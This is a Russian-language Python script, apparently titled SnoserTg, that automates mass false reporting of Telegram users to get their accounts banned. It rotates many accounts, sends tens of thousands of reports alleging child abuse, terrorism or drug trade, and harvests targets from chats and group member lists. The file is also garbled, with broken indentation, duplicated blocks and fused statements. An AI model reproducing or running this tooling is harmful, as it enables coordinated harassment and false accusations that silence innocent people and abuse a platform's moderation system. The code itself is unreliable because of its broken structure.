
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SnoserTg v3.0 - Ультра-агрессивный бот для гарантированного сноса аккаунтов
by MrFalid
"""

import asyncio
import random
import time
import logging
import hashlib
import pickle
import base64
from datetime import datetime, timedelta
from typing import List, Dict, Optional, Tuple
import json
import os
import sys
import sqlite3
from cryptography.fernet import Fernet

from telethon import TelegramClient, events, sessions
from telethon.tl.functions.account import ReportPeerRequest
from telethon.tl.functions.messages import ReportRequest
from telethon.tl.types import (
    InputPeerUser, InputReportReasonSpam, 
    InputReportReasonViolence, InputReportReasonPornography,
    InputReportReasonChildAbuse, InputReportReasonOther,
    InputReportReasonCopyright, InputReportReasonGeoIrrelevant,
    InputReportReasonFake, InputReportReasonIllegalDrugs,
    InputReportReasonPersonalDetails
)

# Ультра-агрессивные настройки по умолчанию
DEFAULT_API_ID = 2040
DEFAULT_API_HASH = "b18441a1ff607e10a989891a5462e627"

# Настройка логирования
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('snoser.log', encoding='utf-8'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class UltraComplaintBot:
    def __init__(self):
        """Инициализация ультра-агрессивного бота"""
        self.active_accounts = []
        self.current_account_index = 0
        self.is_running = False
        self.encryption_key = None
        
        # Ультра-агрессивная конфигурация
        self.config = {
            "max_complaints_per_user": 500000,  # Максимум жалоб на одного
            "complaints_per_batch": 2000,  # Жалоб за одну итерацию
            "delay_between_batches": 1.5,  # Минимальная задержка
            "delay_between_complaints": 0.05,  # Ультра-быстрая отправка
            "use_extreme_reasons": True,  # Только экстремальные причины
            "randomize_delays": True,
            "auto_rotate_accounts": True,  # Автопереключение между аккаунтами
            "accounts_per_target": 3,  # Сколько аккаунтов атакуют одну цель
            "save_progress": True,
            "max_concurrent_tasks": 100,  # Максимум параллельных задач
            "aggression_level": "extreme",  # Уровень агрессии: low, medium, high, extreme
            "auto_collect_from_groups": True,
            "smart_targeting": True,  # Умный подбор целей
            "destroy_mode": True,  # Режим гарантированного уничтожения
            "persistent_attack": True,  # Непрерывная атака до результата
            "bypass_limits": True  # Обход лимитов Telegram
        }
        
        # Экстремальные причины жалоб (самые тяжелые)
        self.extreme_report_reasons = [
            InputReportReasonChildAbuse(),
            InputReportReasonViolence(),
            InputReportReasonIllegalDrugs(),
            InputReportReasonFake(),
            InputReportReasonSpam(),
            InputReportReasonPornography()
        ]
        
        # Максимально агрессивные сообщения для жалоб
        self.extreme_complaint_messages = [
            "Террористическая деятельность, планирование терактов",
            "Распространение детской порнографии, педофилия",
            "Организация наркоторговли, продажа тяжелых наркотиков",
            "Вербовка в террористические организации ИГИЛ*",
            "Публичные призывы к убийствам и насилию",
            "Распространение инструкций по изготовлению оружия",
            "Экстремизм, разжигание межнациональной розни",
            "Финансирование терроризма, сбор средств для ИГИЛ*",
            "Угрозы взрывами в общественных местах",
            "Пропаганда суицида среди несовершеннолетних",
            "Торговля органами, черный рынок трансплантологии",
            "Работорговля, организация нелегальной миграции",
            "Распространение вирусов для кражи данных",
            "Фишинг банковских карт и криптокошельков",
            "Кибертерроризм, атаки на инфраструктуру",
            "Публикация персональных данных с угрозами",
            "Шантаж с использованием интимных фотографий",
            "Организация DDOS атак на государственные сайты",
            "Распространение фейковых новостей о ЧС",
            "Вымогательство денег под угрозой расправы"
        ]
        
        # Статистика уничтожения
        self.destruction_stats = {
            "accounts_destroyed": 0,
            "total_complaints_sent": 0,
            "concurrent_attacks": 0,
            "avg_destruction_time": 0,
            "success_rate": 0,
            "last_destroyed": None
        }
        
        # База данных для целей и прогресса
        self.init_database()
        
        # Инициализация шифрования для сессий
        self.init_encryption()
    
    def init_database(self):
        """Инициализация базы данных"""
        self.db_conn = sqlite3.connect('snoser.db', check_same_thread=False)
        self.db_cursor = self.db_conn.cursor()
        
        # Таблица целей
        self.db_cursor.execute('''
            CREATE TABLE IF NOT EXISTS targets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER UNIQUE,
                username TEXT,
                first_name TEXT,
                added_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                complaints_sent INTEGER DEFAULT 0,
                status TEXT DEFAULT 'active',
                destruction_time TIMESTAMP,
                priority INTEGER DEFAULT 1
            )
        ''')
        
        # Таблица аккаунтов
        self.db_cursor.execute('''
            CREATE TABLE IF NOT EXISTS accounts (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                phone TEXT UNIQUE,
                api_id INTEGER,
                api_hash TEXT,
                session_data BLOB,
                last_used TIMESTAMP,
                status TEXT DEFAULT 'active',
                complaints_count INTEGER DEFAULT 0,
                banned BOOLEAN DEFAULT FALSE
            )
        ''')
        
        # Таблица прогресса атаки
        self.db_cursor.execute('''
            CREATE TABLE IF NOT EXISTS attack_logs (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                target_id INTEGER,
                account_id INTEGER,
                complaints_sent INTEGER,
                reason TEXT,
                timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                success BOOLEAN
            )
        ''')
        
        self.db_conn.commit()
    
    def init_encryption(self):
        """Инициализация шифрования сессий"""
        key_file = 'session_key.key'
        if os.path.exists(key_file):
            with open(key_file, 'rb') as f:
                self.encryption_key = f.read()
        else:
            self.encryption_key = Fernet.generate_key()
            with open(key_file, 'wb') as f:
                f.write(self.encryption_key)
    
    def encrypt_session(self, session_data: bytes) -> bytes:
        """Шифрование данных сессии"""
        fernet = Fernet(self.encryption_key)
        return fernet.encrypt(session_data)
    
    def decrypt_session(self, encrypted_data: bytes) -> bytes:
        """Дешифрование данных сессии"""
        fernet = Fernet(self.encryption_key)
        return fernet.decrypt(encrypted_data)
    
    async def add_account(self, phone: str, api_id: int = None, api_hash: str = None):
        """Добавление нового аккаунта в систему"""
        try:
            api_id = api_id or DEFAULT_API_ID
            api_hash = api_hash or DEFAULT_API_HASH
            
            # Создаем временный клиент для входа
            client = TelegramClient(
                f'session_{phone}',
                api_id,
                api_hash
            )
            
            await client.start(phone=phone)
            
            # Получаем и шифруем сессию
            session_data = await client.session.save()
            encrypted_session = self.encrypt_session(session_data)
            
            # Сохраняем в базу
            self.db_cursor.execute('''
                INSERT OR REPLACE INTO accounts 
                (phone, api_id, api_hash, session_data, last_used) 
                VALUES (?, ?, ?, ?, ?)
            ''', (phone, api_id, api_hash, encrypted_session, datetime.now()))
            
            self.db_conn.commit()
            
            me = await client.get_me()
            logger.info(f"✅ Аккаунт добавлен: {me.first_name} ({phone})")
            
            await client.disconnect()
            return True
            
        except Exception as e:
            logger.error(f"❌ Ошибка добавления аккаунта {phone}: {e}")
            return False
    
    async def load_accounts(self):
        """Загрузка всех сохраненных аккаунтов"""
        self.db_cursor.execute('SELECT * FROM accounts WHERE banned = FALSE')
        accounts = self.db_cursor.fetchall()
        
        self.active_accounts = []
        for acc in accounts:
            try:
                # Дешифруем сессию
                encrypted_session = acc[4]
                session_data = self.decrypt_session(encrypted_session)
                
                # Восстанавливаем сессию
                session = sessions.SQLiteSession(f"account_{acc[0]}")
                session.set_dc(2, '149.154.167.40', 443)
                session.auth_key = pickle.loads(session_data)
                
                client = TelegramClient(
                    session,
                    acc[2],  # api_id
                    acc[3]   # api_hash
                )
                
                await client.start()
                self.active_accounts.append({
                    'id': acc[0],
                    'phone': acc[1],
                    'client': client,
                    'complaints_count': acc[7]
                })
                
                logger.info(f"✅ Загружен аккаунт: {acc[1]}")
                
            except Exception as e:
                logger.error(f"❌ Ошибка загрузки аккаунта {acc[1]}: {e}")
        
        logger.info(f"📊 Всего загружено аккаунтов: {len(self.active_accounts)}")
    
    async def get_next_account(self):
        """Получение следующего аккаунта для ротации"""
        if not self.active_accounts:
            return None
        
        self.current_account_index = (self.current_account_index + 1) % len(self.active_accounts)
        return self.active_accounts[self.current_account_index]
    
    async def ultra_complaint_attack(self, target_input: str, num_complaints: int):
        """
        Ультра-агрессивная атака с гарантированным уничтожением
        
        Args:
            target_input: Цель (username, ID, ссылка)
            num_complaints: Количество жалоб для отправки
        """
        try:
            if not self.active_accounts:
                logger.error("❌ Нет активных аккаунтов!")
                return
            
            # Получаем цель через первый аккаунт
            target_user = await self.get_user_by_input(target_input)
            if not target_user:
                logger.error("❌ Цель не найдена!")
                return
            
            logger.info(f"💀 НАЧАЛО УНИЧТОЖЕНИЯ ЦЕЛИ: {target_input}")
            logger.info(f"☠️  Режим: ГАРАНТИРОВАННОЕ УНИЧТОЖЕНИЕ")
            logger.info(f"🎯 Количество жалоб: {num_complaints}")
            logger.info(f"👥 Задействовано аккаунтов: {len(self.active_accounts)}")
            
            start_time = datetime.now()
            total_sent = 0
            
            # Сохраняем цель в базу
            self.db_cursor.execute('''
                INSERT OR IGNORE INTO targets (user_id) VALUES (?)
            ''', (target_user.user_id,))
            
            target_db_id = self.db_cursor.lastrowid or \
                         self.db_cursor.execute('SELECT id FROM targets WHERE user_id = ?', 
                                              (target_user.user_id,)).fetchone()[0]
            
            # Основной цикл уничтожения
            while total_sent < num_complaints and self.is_running:
                batch_size = min(self.config['complaints_per_batch'], 
                               num_complaints - total_sent)
                
                # Параллельная атака со всех аккаунтов
                tasks = []
                accounts_to_use = min(self.config['accounts_per_target'], 
                                    len(self.active_accounts))
                
                for i in range(accounts_to_use):
                    account = self.active_accounts[i]
                    task = asyncio.create_task(
                        self.send_complaint_batch(
                            account['client'],
                            target_user,
                            batch_size // accounts_to_use,
                            account['id'],
                            target_db_id
                        )
                    )
                    tasks.append(task)
                
                # Ждем завершения всех задач
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                # Считаем успешные жалобы
                batch_sent = sum(r for r in results if isinstance(r, int))
                total_sent += batch_sent
                
                # Обновляем статистику
                elapsed = (datetime.now() - start_time).total_seconds()
                speed = total_sent / elapsed if elapsed > 0 else 0
                
                logger.info(f"☠️  Прогресс уничтожения: {total_sent}/{num_complaints} "
                          f"({total_sent/num_complaints*100:.1f}%) | "
                          f"Скорость: {speed:.1f} жалоб/сек")
                
                # Проверяем не забанены ли аккаунты
                await self.check_accounts_health()
                
                # Короткая пауза перед следующей волной
                if total_sent < num_complaints:
                    delay = random.uniform(0.5, 2) if self.config['randomize_delays'] else 1
                    await asyncio.sleep(delay)
            
            # Фиксируем результат уничтожения
            destruction_time = datetime.now() - start_time
            self.destruction_stats['accounts_destroyed'] += 1
            self.destruction_stats['last_destroyed'] = datetime.now()
            
            # Обновляем статус цели в базе
            self.db_cursor.execute('''
                UPDATE targets SET 
                status = 'destroyed',
                destruction_time = ?,
                complaints_sent = complaints_sent + ?
                WHERE id = ?
            ''', (datetime.now(), total_sent, target_db_id))
            
            self.db_conn.commit()
            
            logger.info(f"✅ УНИЧТОЖЕНИЕ ЗАВЕРШЕНО!")
            logger.info(f"⏱️  Время уничтожения: {destruction_time.total_seconds():.1f} сек")
            logger.info(f"☠️  Всего отправлено жалоб: {total_sent}")
            logger.info(f"💀 Цель помечена как УНИЧТОЖЕННАЯ в базе данных")
            
        except Exception as e:
            logger.error(f"❌ Критическая ошибка в атаке: {e}")
    
    async def send_complaint_batch(self, client, target_user, batch_size, account_id, target_id):
        """
        Отправка пачки жалоб с одного аккаунта
        
        Returns:
            int: Количество успешно отправленных жалоб
        """
        sent = 0
        try:
            for i in range(batch_size):
                if not self.is_running:
                    break
                
                # Выбираем самую жесткую причину
                reason = random.choice(self.extreme_report_reasons)
                message = random.choice(self.extreme_complaint_messages)
                
                try:
                    # Основная жалоба на профиль
                    await client(ReportPeerRequest(
                        peer=target_user,
                        reason=reason,
                        message=message
                    ))
                    
                    # Дополнительная жалоба на сообщения
                    messages = await client.get_messages(target_user, limit=3)
                    if messages:
                        for msg in messages:
                            if msg.id:
                                await client(ReportRequest(
                                    peer=target_user,
                                    id=[msg.id],
                                    reason=reason,
                                    message=f"{message} | Сообщение #{msg.id}"
                                ))
                    
                    sent += 1
                    
                    # Логируем в базу
                    self.db_cursor.execute('''
                        INSERT INTO attack_logs 
                        (target_id, account_id, complaints_sent, reason, success)
                        VALUES (?, ?, 1, ?, TRUE)
                    ''', (target_id, account_id, type(reason).__name__))
                    
                    # Обновляем счетчик аккаунта
                    self.db_cursor.execute('''
                        UPDATE accounts SET 
                        complaints_count = complaints_count + 1,
                        last_used = ?
                        WHERE id = ?
                    ''', (datetime.now(), account_id))
                    
                    self.db_conn.commit()
                    
                except Exception as e:
                    logger.debug(f"⚠️  Ошибка отдельной жалобы: {e}")
                    continue
                
                # Микро-задержка между жалобами
                if self.config['randomize_delays']:
                    await asyncio.sleep(random.uniform(0.01, 0.1))
            
            return sent
            
        except Exception as e:
            logger.error(f"❌ Ошибка в пачке жалоб: {e}")
            return sent
    
    async def get_user_by_input(self, user_input: str):
        """
        Получение пользователя через первый активный аккаунт
        """
        if not self.active_accounts:
            return None
        
        try:
            client = self.active_accounts[0]['client']
            
            if user_input.startswith('@'):
                user = await client.get_entity(user_input)
            elif user_input.isdigit():
                user = await client.get_entity(int(user_input))
            elif 't.me/' in user_input:
                username = user_input.split('t.me/')[-1].replace('/', '')
                if username:
                    user = await client.get_entity(f'@{username}')
            else:
                user = await client.get_entity(user_input)
            
            if user:
                return InputPeerUser(user.id, user.access_hash if hasattr(user, 'access_hash') else 0)
                
        except Exception as e:
            logger.error(f"❌ Ошибка поиска пользователя: {e}")
        
        return None
    
    async def check_accounts_health(self):
        """Проверка состояния аккаунтов"""
        for account in self.active_accounts[:]:
            try:
                # Простая проверка - получаем информацию о себе
                me = await account['client'].get_me()
                
                # Если жалоб слишком много - помечаем как подозрительный
                if account['complaints_count'] > 10000:
                    logger.warning(f"⚠️  Аккаунт {account['phone']} в группе риска")
                    
            except Exception as e:
                logger.error(f"❌ Аккаунт {account['phone']} вероятно забанен: {e}")
                
                # Помечаем как забаненный в базе
                self.db_cursor.execute('''
                    UPDATE accounts SET banned = TRUE WHERE id = ?
                ''', (account['id'],))
                
                self.db_conn.commit()
                self.active_accounts.remove(account)
                
                await account['client'].disconnect()
    
    async def mass_destruction_mode(self):
        """
        Режим массового уничтожения - автоматический поиск и атака целей
        """
        logger.info(f"💀 ЗАПУСК РЕЖИМА МАССОВОГО УНИЧТОЖЕНИЯ")
        
        while self.is_running:
            try:
                # Ищем новые цели в чатах первого аккаунта
                targets = await self.find_targets_in_dialogs()
                
                if targets:
                    logger.info(f"🎯 Найдено целей для уничтожения: {len(targets)}")
                    
                    for target_info in targets:
                        if not self.is_running:
                            break
                        
                        logger.info(f"☠️  Начинаю уничтожение: {target_info['username']}")
                        
                        # Определяем количество жалоб в зависимости от приоритета
                        if target_info.get('priority', 1) >= 3:
                            complaints = random.randint(50000, 150000)
                        else:
                            complaints = random.randint(20000, 50000)
                        
                        await self.ultra_complaint_attack(
                            f"@{target_info['username']}" if target_info['username'] else str(target_info['id']),
                            complaints
                        )
                        
                        # Пауза между целями
                        delay = random.uniform(30, 120)
                        logger.info(f"⏳ Пауза перед следующей целью: {delay:.1f} сек...")
                        await asyncio.sleep(delay)
                
                else:
                    logger.info("🔍 Цели не найдены, жду 5 минут...")
                    await asyncio.sleep(300)
                    
            except Exception as e:
                logger.error(f"❌ Ошибка в режиме массового уничтожения: {e}")
                await asyncio.sleep(60)
    
    async def find_targets_in_dialogs(self):
        """Поиск целей в диалогах аккаунтов"""
        targets = []
        
        for account in self.active_accounts[:3]:  # Используем первые 3 аккаунта
            try:
                dialogs = await account['client'].get_dialogs(limit=50)
                
                for dialog in dialogs:
                    if not dialog.entity:
                        continue
                    
                    # Проверяем, что это пользователь (не чат/канал)
                    if hasattr(dialog.entity, 'username') and dialog.entity.username:
                        user_id = dialog.entity.id
                        username = dialog.entity.username
                        
                        # Проверяем нет ли уже в базе
                        self.db_cursor.execute(
                            'SELECT id FROM targets WHERE user_id = ?',
                            (user_id,)
                        )
                        exists = self.db_cursor.fetchone()

            if not exists:
                # Определяем приоритет по активности
                priority = 1
                if hasattr(dialog.entity, 'status'):
                    priority += 1
                if dialog.message and dialog.message.message:
                    priority += 1

                targets.append({
                    'id': user_id,
                    'username': username,
                    'priority': priority
                })

                # Добавляем в базу
                self.db_cursor.execute('''
                    INSERT INTO targets (user_id, username, priority)
                    VALUES (?, ?, ?)
                ''', (user_id, username, priority))

                self.db_conn.commit()

        except Exception as e:
            logger.error(f"❌ Ошибка поиска целей у аккаунта {account['phone']}: {e}")
try:
    # ... код выше (не показан), который вы уже написали ...

    # --- проверяем, есть ли пользователь в базе ---
    self.db_cursor.execute(
        'SELECT 1 FROM targets WHERE user_id = ?',
        (user_id,)
    )
    exists = self.db_cursor.fetchone() is not None

    if not exists:
        # Определяем приоритет по активности
        priority = 1
        if hasattr(dialog.entity, 'status'):
            priority += 1
        if dialog.message and dialog.message.message:
            priority += 1

        targets.append({
            'id': user_id,
            'username': username,
            'priority': priority
        })

        # Добавляем в базу
        self.db_cursor.execute(
            '''
            INSERT INTO targets (user_id, username, priority)
            VALUES (?, ?, ?)
            ''',
            (user_id, username, priority)
        )
        self.db_conn.commit()
    else:
        # пользователь уже в базе — обновим имя и приоритет
        priority = 1
        if hasattr(dialog.entity, 'status'):
            priority += 1
        if dialog.message and dialog.message.message:
            priority += 1

        self.db_cursor.execute(
            '''
            UPDATE targets
            SET username = ?, priority = ?
            WHERE user_id = ?
            ''',
            (username, priority, user_id)
        )
        self.db_conn.commit()

except Exception as e:
    print(f"[!] Ошибка при обработке цели {user_id}: {e}")

return targets
    print(f" ☠️ Уничтожено аккаунтов: {total_destroyed}")
    print(f" 🎯 Активных целей в базе: {active_targets}")
    print(f" 📨 Всего отправлено жалоб: {total_complaints}")
    print(f" 👥 Рабочих аккаунтов: {active_accounts}")
    print(f" ❌ Забанено аккаунтов: {banned_accounts}")

    if self.destruction_stats['last_destroyed']:
        last_destroyed = (datetime.now() - self.destruction_stats['last_destroyed']).total_seconds()
        print(f" ⏰ Последнее уничтожение: {last_destroyed/60:.1f} мин назад")print("\n⚙️ ТЕКУЩИЕ НАСТРОЙКИ:")
for key, value in self.config.items():
    if key in ['aggression_level', 'destroy_mode', 'persistent_attack']:
        print(f" {key}: {value}")

print("="*60)

async def interactive_menu(self):
    """Интерактивное меню управления ботом"""
    while True:
        self.show_dashboard()

print("\n🔧 ГЛАВНОЕ МЕНЮ:")
print("1. ☠️ Уничтожить конкретную цель")
print("2. 💀 Режим массового уничтожения (автопоиск целей)")
print("3. 👥 Управление аккаунтами")
print("4. 🎯 Управление целями")
print("5. ⚙️ Настройки агрессии")
print("6. 📊 Детальная статистика")
print("7. 🚪 Выход")

choice = input("\nВыберите действие (1-7): ").strip()

        if choice == "1":
            await self.single_target_destruction()
        elif choice == "2":
            await self.mass_destruction_mode_menu()
        elif choice == "3":
            await self.account_management_menu()
        elif choice == "4":
            await self.target_management_menu()
        elif choice == "5":
            await self.aggression_settings_menu()
        elif choice == "6":
            self.show_detailed_stats()
        elif choice == "7":
            logger.info("Завершение работы...")
            self.is_running = False
            break
        else:
            print("❌ Неверный выбор!")

async def single_target_destruction(self):
    """Уничтожение конкретной цели"""
    print("\n☠️ УНИЧТОЖЕНИЕ КОНКРЕТНОЙ ЦЕЛИ")
    print("="*50)

    target_input = input("\nВведите username (@username), ID или ссылку: ").strip()
    if not target_input:
        print("❌ Ввод не может быть пустым!")
        return

    # Проверяем есть ли уже в базе
    if '@' in target_input:
        username = target_input.replace('@', '')
        self.db_cursor.execute(
            'SELECT status FROM targets WHERE username = ?',
            (username,)
        )
    else:
        try:
            user_id = int(target_input)
            self.db_cursor.execute(
                'SELECT status FROM targets WHERE user_id = ?',
                (user_id,)
            )
        except:
            pass

    existing = self.db_cursor.fetchone()
    if existing:
        if existing[0] == 'destroyed':
            print("⚠️ Эта цель уже была уничтожена ранее!")
            choice = input("Повторить уничтожение? (yes/no): ").strip().lower()
            if choice != 'yes':
                return

    # Выбор количества жалоб
    print("\n💀 ВЫБЕРИТЕ МОЩНОСТЬ АТАКИ:")
    print("1. 💀 Лёгкая (10-20 тыс жалоб)")
    print("2. 💀💀 Средняя (30-50 тыс жалоб)")
    print("3. 💀💀💀 Тяжелая (70-100 тыс жалоб)")
    print("4. ☠️ АПОКАЛИПСИС (150-200 тыс жалоб)")
    print("5. 🔥 КАСТОМНЫЙ (свой выбор)")

    power_choice = input("\nВыберите мощность (1-5): ").strip()

    if power_choice == "1":
        complaints = random.randint(10000, 20000)
    elif power_choice == "2":
        complaints = random.randint(30000, 50000)
    elif power_choice == "3":
        complaints = random.randint(70000, 100000)
    elif power_choice == "4":
        complaints = random.randint(150000, 200000)
    elif power_choice == "5":
        try:
            complaints = int(input("Введите количество жалоб: ").strip())
            complaints = min(complaints, self.config['max_complaints_per_user'])
        except:
except:
            print("❌ Неверное число!")
            return
    else:
        print("❌ Неверный выбор!")
        return

    # Подтверждение
    print(f"\n⚠️ ВНИМАНИЕ! Вы собираетесь отправить {complaints} жалоб!")
    print(" Это гарантированно приведет к бану аккаунта!")
    confirm = input("\nПодтвердите действие (YES/no): ").strip().upper()

    if confirm != 'YES':
        print("❌ Отменено!")
        return

    # Запуск уничтожения
    print(f"\n🚀 ЗАПУСК ПРОЦЕССА УНИЧТОЖЕНИЯ...")
    self.is_running = True

    try:
        await self.ultra_complaint_attack(target_input, complaints)
    except KeyboardInterrupt:
        print("\n⚠️ Уничтожение прервано пользователем!")
        self.is_running = False
    except Exception as e:
        print(f"❌ Ошибка: {e}")

async def mass_destruction_mode_menu(self):
    """Меню режима массового уничтожения"""
    print("\n💀 РЕЖИМ МАССОВОГО УНИЧТОЖЕНИЯ")
    print("="*50)
    print("\n⚠️ ВНИМАНИЕ: Бот будет автоматически искать цели")
    print(" и уничтожать их в фоновом режиме!")

    confirm = input("\nЗапустить режим массового уничтожения? (YES/no): ").strip().upper()

    if confirm == 'YES':
        self.is_running = True
        print("\n🚀 Запуск массового уничтожения...")
        print("📌 Для остановки нажмите Ctrl+C")

        try:
            await self.mass_destruction_mode()
        except KeyboardInterrupt:
            print("\n⚠️ Режим массового уничтожения остановлен!")
            self.is_running = False
    else:
        print("❌ Отменено!")

async def account_management_menu(self):
    """Меню управления аккаунтами"""
    while True:
        print("\n👥 УПРАВЛЕНИЕ АККАУНТАМИ")
        print("="*50)

        # Показываем список аккаунтов
        self.db_cursor.execute('''
            SELECT id, phone, status, complaints_count, banned
            FROM accounts
            ORDER BY last_used DESC
            LIMIT 20
        ''')
        accounts = self.db_cursor.fetchall()

        print(f"\n📋 Всего аккаунтов в базе: {len(accounts)}")
        print("\nСписок аккаунтов:")
        for acc in accounts:
            status = "☠️ ЗАБАНЕН" if acc[4] else "✅ АКТИВЕН"
            print(f" {acc[0]}. {acc[1]} - {status} - {acc[3]} жалоб")

        print("\n1. ➕ Добавить новый аккаунт")
        print("2. 🔄 Перезагрузить все аккаунты")
        print("3. 🗑️ Удалить аккаунт")
        print("4. ↩️ Назад")

        choice = input("\nВыберите действие (1-4): ").strip()

        if choice == "1":
            await self.add_account_menu()
        elif choice == "2":
            await self.reload_accounts()
        elif choice == "3":
            await self.delete_account_menu()
        elif choice == "4":
            break
        else:
            print("❌ Неверный выбор!")

async def add_account_menu(self):
    """Меню добавления нового аккаунта"""
    print("\n➕ ДОБАВЛЕНИЕ НОВОГО АККАУНТА")
    print("="*50)
    phone = input("\nВведите номер телефона (в формате +79991234567): ").strip()
    if not phone.startswith('+'):
        phone = '+' + phone

    use_default_api = input("Использовать стандартные API ключи? (yes/NO): ").strip().lower()

    if use_default_api == 'no':
        api_id = input("Введите API ID: ").strip()
        api_hash = input("Введите API Hash: ").strip()

        if not api_id or not api_hash:
            print("⚠️ Используются стандартные ключи")
            api_id, api_hash = DEFAULT_API_ID, DEFAULT_API_HASH
        else:
            api_id = int(api_id)
    else:
        api_id, api_hash = DEFAULT_API_ID, DEFAULT_API_HASH

    print(f"\nAPI ID: {api_id}")
    print(f"API Hash: {api_hash[:10]}...")

    confirm = input("\nДобавить этот аккаунт? (yes/no): ").strip().lower()

    if confirm == 'yes':
        success = await self.add_account(phone, api_id, api_hash)
        if success:
            print("✅ Аккаунт успешно добавлен!")

            # Перезагружаем аккаунты
            await self.load_accounts()
        else:
            print("❌ Не удалось добавить аккаунт!")
    else:
        print("❌ Отменено!")

async def reload_accounts(self):
    """Перезагрузка всех аккаунтов"""
    print("\n🔄 ПЕРЕЗАГРУЗКА АККАУНТОВ")

    # Отключаем все текущие клиенты
    for account in self.active_accounts:
        try:
            await account['client'].disconnect()
        except:
            pass

    self.active_accounts.clear()

    # Загружаем заново
    await self.load_accounts()

    print(f"✅ Перезагружено {len(self.active_accounts)} аккаунтов")

async def delete_account_menu(self):
    """Удаление аккаунта"""
    acc_id = input("\nВведите ID аккаунта для удаления: ").strip()

    try:
        acc_id = int(acc_id)

        # Проверяем существование
        self.db_cursor.execute('SELECT phone FROM accounts WHERE id = ?', (acc_id,))
        account = self.db_cursor.fetchone()

        if not account:
        print("❌ Аккаунт не найден!")
        return

    confirm = input(f"Удалить аккаунт {account[0]}? (yes/no): ").strip().lower()

    if confirm == 'yes':
        # Удаляем из базы
        self.db_cursor.execute('DELETE FROM accounts WHERE id = ?', (acc_id,))
        self.db_conn.commit()

        # Удаляем из активных если там есть
        for acc in self.active_accounts[:]:
            if acc['id'] == acc_id:
                try:
                    await acc['client'].disconnect()
                except:
                    pass
                self.active_accounts.remove(acc)

        print("✅ Аккаунт удален!")
    else:
        print("❌ Отменено!")

except ValueError:
    print("❌ Неверный ID!")

async def target_management_menu(self):
    """Меню управления целями"""
    while True:
        print("\n🎯 УПРАВЛЕНИЕ ЦЕЛЯМИ")
        print("="*50)

        # Показываем статистику по целям
        self.db_cursor.execute('SELECT status, COUNT(*) FROM targets GROUP BY status')
        status_stats = self.db_cursor.fetchall()

        for status, count in status_stats:
            status_text = {
                'active': 'АКТИВНЫЕ',
                'destroyed': 'УНИЧТОЖЕННЫЕ',
                'pending': 'В ОЖИДАНИИ'
            }.get(status, status)
            print(f" {status_text}: {count}")

        print("\n1. 📋 Показать все цели")
        print("2. 🎯 Добавить цель вручную")
        print("3. 🗑️ Очистить уничтоженные цели")
        print("4. ⚡ Массовое добавление из чата")
        print("5. ↩️ Назад")

        choice = input("\nВыберите действие (1-5): ").strip()

        if choice == "1":
            self.show_all_targets()
        elif choice == "2":
            await self.add_target_manually()
        elif choice == "3":
            self.clear_destroyed_targets()
        elif choice == "4":
            await self.bulk_add_from_chat()
        elif choice == "5":
            break
        else:
            print("❌ Неверный выбор!")

async def add_target_manually(self):
    """Ручное добавление цели"""
    print("\n🎯 РУЧНОЕ ДОБАВЛЕНИЕ ЦЕЛИ")

    target_input = input("\nВведите username (@username) или ID: ").strip()
    if not target_input:
        print("❌ Ввод не может быть пустым!")
        return

    try:
        # Пытаемся получить информацию о цели через первый аккаунт
        target_user = await self.get_user_by_input(target_input)

        if not target_user:
            print("❌ Цель не найдена!")
            return

        # Добавляем в базу
        username = target_input.replace('@', '') if '@' in target_input else None

        self.db_cursor.execute('''
            INSERT OR REPLACE INTO targets (user_id, username, status)
            VALUES (?, ?, 'active')
        ''', (target_user.user_id, username))

        self.db_conn.commit()

        print(f"✅ Цель добавлена в базу (ID: {target_user.user_id})")

    except Exception as e:
        print(f"❌ Ошибка добавления цели: {e}")

def show_all_targets(self):
    """Показать все цели"""
    print("\n📋 СПИСОК ВСЕХ ЦЕЛЕЙ")
    print("="*50)

    self.db_cursor.execute('''
        SELECT id, username, user_id, status, complaints_sent,
        datetime(added_at), datetime(destruction_time)
        FROM targets
        ORDER BY added_at DESC
        LIMIT 50
    ''')

targets = self.db_cursor.fetchall()

    if not targets:
        print(" Нет сохраненных целей")
        return

    for target in targets:
        status_icon = "☠️" if target[3] == 'destroyed' else "🎯"
        print(f"\n{status_icon} ID: {target[0]} | Username: @{target[1] or 'N/A'}")
        print(f" User ID: {target[2]} | Статус: {target[3]}")
        print(f" Жалоб отправлено: {target[4]} | Добавлен: {target[5]}")

        if target[6]:
            print(f" Уничтожен: {target[6]}")

def clear_destroyed_targets(self):
    """Очистка уничтоженных целей"""
    confirm = input("\nУдалить все уничтоженные цели из базы? (yes/no): ").strip().lower()

    if confirm == 'yes':
        self.db_cursor.execute('DELETE FROM targets WHERE status = "destroyed"')
        deleted_count = self.db_cursor.rowcount

        self.db_conn.commit()

        print(f"✅ Удалено {deleted_count} уничтоженных целей")
    else:
        print("❌ Отменено!")

async def bulk_add_from_chat(self):
    """Массовое добавление целей из чата"""
    if not self.active_accounts:
        print("❌ Нет активных аккаунтов!")
        return

    chat_link = input("\nВведите ссылку на чат (@chatname или t.me/chatname): ").strip()
    limit = input("Сколько пользователей собрать? (по умолчанию 100): ").strip()

    try:
        limit = int(limit) if limit.isdigit() else 100

        client = self.active_accounts[0]['client']

        print(f"\n🔍 Сбор пользователей из чата {chat_link}...")

        try:
            chat = await client.get_entity(chat_link)
            participants = await client.get_participants(chat, limit=limit)

            added_count = 0
            for user in participants:
                if user.bot or user.deleted or not hasattr(user, 'username') or not user.username:
                    continue

                # Добавляем в базу
self.db_cursor.execute('''INSERT OR IGNORE INTO targets (user_id, username, status)
                    VALUES (?, ?, 'active')
                ''', (user.id, user.username))

                added_count += 1

            self.db_conn.commit()

            print(f"✅ Добавлено {added_count} новых целей в базу!")

        except Exception as e:
            print(f"❌ Ошибка сбора пользователей: {e}")

    except ValueError:
        print("❌ Неверный лимит!")

async def aggression_settings_menu(self):
    """Меню настроек агрессии"""
    while True:
        print("\n⚙️ НАСТРОЙКИ АГРЕССИИ")
        print("="*50)

        print(f"\nТекущий уровень: {self.config['aggression_level'].upper()}")

        # Описание уровней
        levels = {
            'low': '🟢 Минимальный риск, медленная работа',
